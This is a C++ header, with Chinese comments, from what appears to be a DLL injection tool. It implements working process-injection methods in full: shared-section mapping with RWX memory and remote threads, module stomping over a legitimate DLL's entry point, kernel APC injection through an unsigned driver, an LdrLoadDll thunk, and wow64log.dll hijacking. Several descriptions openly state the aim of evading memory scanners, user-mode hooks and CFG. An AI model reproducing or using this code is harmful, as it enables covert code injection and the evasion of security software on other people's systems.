// MappingMethods.h - 映射注入 / 模块践踏 / 内核 APC 注入方法（C++ 版）
#pragma once

#include "IInjectMethod.h"
#include "InjectUtils.h"
#include "../drv/Driver.h"

namespace receipt {

// ============ 方法 10：Section Mapping（NtCreateSection 共享节映射） ============
struct SectionMapMethod : IInjectMethod {
    const wchar_t* name() const override { return L"映射注入（Section Mapping）"; }
    const wchar_t* description() const override { return L"NtCreateSection 创建共享节并映射到本地与目标进程，共享节内写 shellcode，目标进程直接执行。不调 WriteProcessMemory。"; }
    bool requiresDriver() const override { return false; }
    bool wow64Only() const override { return false; }

    InjectResult execute(const InjectContext& ctx) override {
        HANDLE hProc = ctx.processHandle;
        HANDLE section = nullptr, localView = nullptr, remoteView = nullptr;
        void* localBase = nullptr;
        void* remoteBase = nullptr;

        void* loadLib = ResolveLoadLibraryW();
        if (!loadLib)
            return InjectResult::failure(L"LoadLibraryW 地址获取失败");

        std::wstring pathWithNull = MakeNullTerminated(ctx.dllPath);
        size_t pathByteLen = pathWithNull.size() * sizeof(wchar_t);
        int scLen = static_cast<int>(BuildLoadLibrary(loadLib, 0).size());
        int total = scLen + static_cast<int>(pathByteLen);
        uint64_t maxSize = (total + 0xFFF) & ~0xFFFULL;
        if (maxSize < 0x1000) maxSize = 0x1000;

        using NtCreateSectionFn = NTSTATUS(NTAPI*)(HANDLE*, ACCESS_MASK, PVOID, uint64_t*, ULONG, ULONG, HANDLE);
        using NtMapViewOfSectionFn = NTSTATUS(NTAPI*)(HANDLE, HANDLE, void**, ULONG_PTR, SIZE_T, uint64_t*, SIZE_T*, ULONG, ULONG, ULONG);
        using NtUnmapViewOfSectionFn = NTSTATUS(NTAPI*)(HANDLE, void*);
        using NtCloseFn = NTSTATUS(NTAPI*)(HANDLE);

        auto ntCreateSection = reinterpret_cast<NtCreateSectionFn>(Resolve(L"ntdll.dll", "NtCreateSection"));
        auto ntMapView = reinterpret_cast<NtMapViewOfSectionFn>(Resolve(L"ntdll.dll", "NtMapViewOfSection"));
        auto ntUnmapView = reinterpret_cast<NtUnmapViewOfSectionFn>(Resolve(L"ntdll.dll", "NtUnmapViewOfSection"));
        auto ntClose = reinterpret_cast<NtCloseFn>(Resolve(L"ntdll.dll", "NtClose"));

        NTSTATUS st = ntCreateSection(&section, SECTION_ALL_ACCESS, nullptr, &maxSize, PAGE_EXECUTE_READWRITE, SEC_COMMIT, nullptr);
        if (st != 0 || !section) {
            wchar_t buf[128]; swprintf_s(buf, L"NtCreateSection 失败（0x%X）", (unsigned)st);
            return InjectResult::failure(buf);
        }

        uint64_t viewSize = 0;
        st = ntMapView(section, GetCurrentProcess(), &localBase, 0, 0, nullptr, &viewSize, 2, 0, PAGE_EXECUTE_READWRITE);
        if (st != 0) { ntClose(section); return InjectResult::failure(L"本地映射失败"); }
        localView = localBase;

        st = ntMapView(section, hProc, &remoteBase, 0, 0, nullptr, &viewSize, 2, 0, PAGE_EXECUTE_READWRITE);
        if (st != 0) {
            ntUnmapView(GetCurrentProcess(), localBase);
            ntClose(section);
            return InjectResult::failure(L"目标映射失败");
        }
        remoteView = remoteBase;

        uint64_t pathAddr = reinterpret_cast<uint64_t>(remoteBase) + scLen;
        std::vector<uint8_t> sc = BuildLoadLibrary(loadLib, pathAddr);
        memcpy(localBase, sc.data(), sc.size());
        memcpy(static_cast<uint8_t*>(localBase) + sc.size(), pathWithNull.c_str(), pathByteLen);

        HANDLE thread = CreateRemoteThread(hProc, nullptr, 0,
            reinterpret_cast<LPTHREAD_START_ROUTINE>(remoteBase), nullptr, 0, nullptr);
        if (!thread) {
            ntUnmapView(hProc, remoteBase);
            ntUnmapView(GetCurrentProcess(), localBase);
            ntClose(section);
            return InjectResult::failure(L"CreateRemoteThread 失败");
        }
        WaitForSingleObject(thread, 5000);
        CloseHandle(thread);

        ntUnmapView(hProc, remoteBase);
        ntUnmapView(GetCurrentProcess(), localBase);
        ntClose(section);

        wchar_t buf[128]; swprintf_s(buf, L"Section Mapping 注入成功（PID %u）", ctx.pid);
        return InjectResult::success(buf);
    }
};

// ============ 方法 11：Module Stomping ============
struct ModuleStompMethod : IInjectMethod {
    const wchar_t* name() const override { return L"模块践踏（Module Stomping）"; }
    const wchar_t* description() const override { return L"覆盖目标进程内合法 DLL 的入口点写入 shellcode，执行后恢复原字节。载荷躲藏在合法模块映像内，规避内存扫描。"; }
    bool requiresDriver() const override { return false; }
    bool wow64Only() const override { return false; }

    InjectResult execute(const InjectContext& ctx) override {
        HANDLE hProc = ctx.processHandle;
        void* loadLib = ResolveLoadLibraryW();
        if (!loadLib)
            return InjectResult::failure(L"LoadLibraryW 地址获取失败");

        // 枚举模块找可践踏的合法 DLL
        HMODULE modules[512] = {0};
        DWORD needed = 0;
        if (!EnumProcessModules(hProc, modules, sizeof(modules), &needed))
            return InjectResult::failure(L"EnumProcessModules 失败");

        static const wchar_t* victims[] = { L"user32.dll", L"gdi32.dll", L"winmm.dll", L"d3d9.dll", L"ole32.dll", L"shell32.dll", L"combase.dll", L"winhttp.dll", L"crypt32.dll", L"uxtheme.dll" };
        HMODULE victim = nullptr;
        int count = needed / sizeof(HMODULE);
        for (int i = 0; i < count && i < 512; i++) {
            wchar_t name[MAX_PATH] = {0};
            GetModuleFileNameExW(hProc, modules[i], name, MAX_PATH);
            std::wstring baseName = name;
            size_t pos = baseName.find_last_of(L"\\/");
            if (pos != std::wstring::npos) baseName = baseName.substr(pos + 1);
            for (size_t j = 0; j < sizeof(victims) / sizeof(victims[0]); j++) {
                if (_wcsicmp(baseName.c_str(), victims[j]) == 0) { victim = modules[i]; break; }
            }
            if (victim) break;
        }
        if (!victim)
            return InjectResult::failure(L"未找到可践踏的合法模块");

        MODULEINFO mi{};
        if (!GetModuleInformation(hProc, victim, &mi, sizeof(mi)))
            return InjectResult::failure(L"GetModuleInformation 失败");
        uint64_t entry = reinterpret_cast<uint64_t>(mi.EntryPoint);

        std::wstring pathWithNull = MakeNullTerminated(ctx.dllPath);
        size_t pathByteLen = pathWithNull.size() * sizeof(wchar_t);
        int scLen = static_cast<int>(BuildLoadLibrary(loadLib, 0).size());
        int payloadLen = scLen + static_cast<int>(pathByteLen);

        std::vector<uint8_t> backup(payloadLen);
        SIZE_T read = 0;
        if (!ReadProcessMemory(hProc, mi.EntryPoint, backup.data(), payloadLen, &read))
            return InjectResult::failure(L"备份入口点失败");

        uint64_t pathAddr = entry + scLen;
        std::vector<uint8_t> sc = BuildLoadLibrary(loadLib, pathAddr);
        std::vector<uint8_t> payload(payloadLen);
        memcpy(payload.data(), sc.data(), sc.size());
        memcpy(payload.data() + sc.size(), pathWithNull.c_str(), pathByteLen);

        DWORD oldProt = 0;
        if (!VirtualProtectEx(hProc, mi.EntryPoint, payloadLen, PAGE_EXECUTE_READWRITE, &oldProt))
            return InjectResult::failure(L"VirtualProtectEx 失败");
        SIZE_T written = 0;
        if (!WriteProcessMemory(hProc, mi.EntryPoint, payload.data(), payloadLen, &written)) {
            VirtualProtectEx(hProc, mi.EntryPoint, payloadLen, oldProt, &oldProt);
            return InjectResult::failure(L"写入 shellcode 失败");
        }

        HANDLE thread = CreateRemoteThread(hProc, nullptr, 0,
            reinterpret_cast<LPTHREAD_START_ROUTINE>(mi.EntryPoint), nullptr, 0, nullptr);
        if (!thread) {
            VirtualProtectEx(hProc, mi.EntryPoint, payloadLen, oldProt, &oldProt);
            WriteProcessMemory(hProc, mi.EntryPoint, backup.data(), payloadLen, &written);
            return InjectResult::failure(L"CreateRemoteThread 失败");
        }
        WaitForSingleObject(thread, 5000);
        CloseHandle(thread);

        VirtualProtectEx(hProc, mi.EntryPoint, payloadLen, oldProt, &oldProt);
        WriteProcessMemory(hProc, mi.EntryPoint, backup.data(), payloadLen, &written);

        wchar_t buf[128]; swprintf_s(buf, L"Module Stomping 注入成功（PID %u）", ctx.pid);
        return InjectResult::success(buf);
    }
};

// ============ 方法 12：内核 APC 注入（需驱动） ============
struct KernelApcMethod : IInjectMethod {
    const wchar_t* name() const override { return L"内核 APC 注入（驱动）"; }
    const wchar_t* description() const override { return L"驱动侧 KeInitializeApc + KeInsertQueueApc 向目标用户线程投递内核 APC，回调中调 LoadLibraryW。全程内核态，绕过用户态 hook。"; }
    bool requiresDriver() const override { return true; }
    bool wow64Only() const override { return false; }

    InjectResult execute(const InjectContext& ctx) override {
        if (!Driver::IsLoaded())
            return InjectResult::failure(L"内核 APC 注入需要先加载驱动（驱动设置页「无签名映射驱动」）");

        void* loadLib = ResolveLoadLibraryW();
        if (!loadLib)
            return InjectResult::failure(L"LoadLibraryW 地址解析失败");

        uint32_t tid = InjectUtils::FindThread(ctx.pid);
        if (tid == 0)
            return InjectResult::failure(L"未找到目标进程的可投递线程");

        if (!Driver::KernelApcInject(ctx.pid, tid, reinterpret_cast<uint64_t>(loadLib), ctx.dllPath))
            return InjectResult::failure(L"内核 APC 注入失败（IOCTL 返回失败）");

        wchar_t buf[128]; swprintf_s(buf, L"内核 APC 注入成功（PID %u, TID %u）", ctx.pid, tid);
        return InjectResult::success(buf);
    }
};

// ============ 方法 13：内核 APC Thunkless（驱动直调 LdrLoadDll） ============
struct KernelApcLdrMethod : IInjectMethod {
    const wchar_t* name() const override { return L"内核 APC Thunkless（LdrLoadDll）"; }
    const wchar_t* description() const override { return L"内核态 APC 直指 ntdll!LdrLoadDll（非 KernelMode 回调即 UserMode APC 指向 LdrLoadDll），绕过 LoadLibrary 系列 hook 与 CFG。"; }
    bool requiresDriver() const override { return true; }
    bool wow64Only() const override { return false; }

    InjectResult execute(const InjectContext& ctx) override {
        if (!Driver::IsLoaded())
            return InjectResult::failure(L"内核 APC 注入需要先加载驱动（驱动设置页「无签名映射驱动」）");

        void* ldrLoadDll = ResolveLdrLoadDll();
        if (!ldrLoadDll)
            return InjectResult::failure(L"LdrLoadDll 地址解析失败");

        uint32_t tid = InjectUtils::FindThread(ctx.pid);
        if (tid == 0)
            return InjectResult::failure(L"未找到目标进程的可投递线程");

        if (!Driver::KernelApcLdrInject(ctx.pid, tid, reinterpret_cast<uint64_t>(ldrLoadDll), ctx.dllPath))
            return InjectResult::failure(L"Thunkless 注入失败（IOCTL 返回失败）");

        wchar_t buf[128]; swprintf_s(buf, L"Thunkless 注入成功（PID %u, TID %u）", ctx.pid, tid);
        return InjectResult::success(buf);
    }
};

// ============ 方法 14：Thunk（Section W→X + 内核 APC，需驱动） ============
struct ThunkMethod : IInjectMethod {
    const wchar_t* name() const override { return L"Thunk（Section W→X + 内核 APC）"; }
    const wchar_t* description() const override { return L"驱动创建 Section 映射（RWX 后翻转为 RX）写入载荷，内核 APC 触发执行，规避 RWX 内存扫描与用户态 hook。"; }
    bool requiresDriver() const override { return true; }
    bool wow64Only() const override { return false; }

    InjectResult execute(const InjectContext& ctx) override {
        if (!Driver::IsLoaded())
            return InjectResult::failure(L"Thunk 注入需要先加载驱动");

        void* ldrLoadDll = ResolveLdrLoadDll();
        if (!ldrLoadDll)
            return InjectResult::failure(L"LdrLoadDll 地址解析失败");

        uint32_t tid = InjectUtils::FindThread(ctx.pid);
        if (tid == 0)
            return InjectResult::failure(L"未找到目标线程");

        if (!Driver::ThunkInject(ctx.pid, tid, reinterpret_cast<uint64_t>(ldrLoadDll), ctx.dllPath))
            return InjectResult::failure(L"Thunk 注入失败（IOCTL 返回失败）");

        wchar_t buf[128]; swprintf_s(buf, L"Thunk 注入成功（PID %u, TID %u）", ctx.pid, tid);
        return InjectResult::success(buf);
    }
};

// ============ 方法 15：wow64log.dll 重解析（需驱动，仅 Wow64） ============
struct Wow64logMethod : IInjectMethod {
    const wchar_t* name() const override { return L"wow64log.dll 重解析（驱动）"; }
    const wchar_t* description() const override { return L"驱动用 IoReplaceFileObjectName 重解析 SysWOW64\\wow64log.dll 文件对象为恶意 DLL，待 32 位进程加载时劫持。仅对 Wow64（x86）进程有效。"; }
    bool requiresDriver() const override { return true; }
    bool wow64Only() const override { return true; }

    InjectResult execute(const InjectContext& ctx) override {
        if (!Driver::IsLoaded())
            return InjectResult::failure(L"wow64log 重解析需要先加载驱动");

        if (!Driver::Wow64logInject(ctx.pid, ctx.dllPath))
            return InjectResult::failure(L"wow64log 重解析失败（IOCTL 返回失败，或目标非 Wow64 进程）");

        wchar_t buf[256];
        swprintf_s(buf, L"wow64log 重解析已触发（PID %u，待进程加载 SysWOW64 映像时生效）", ctx.pid);
        return InjectResult::success(buf);
    }
};

} // namespace receipt
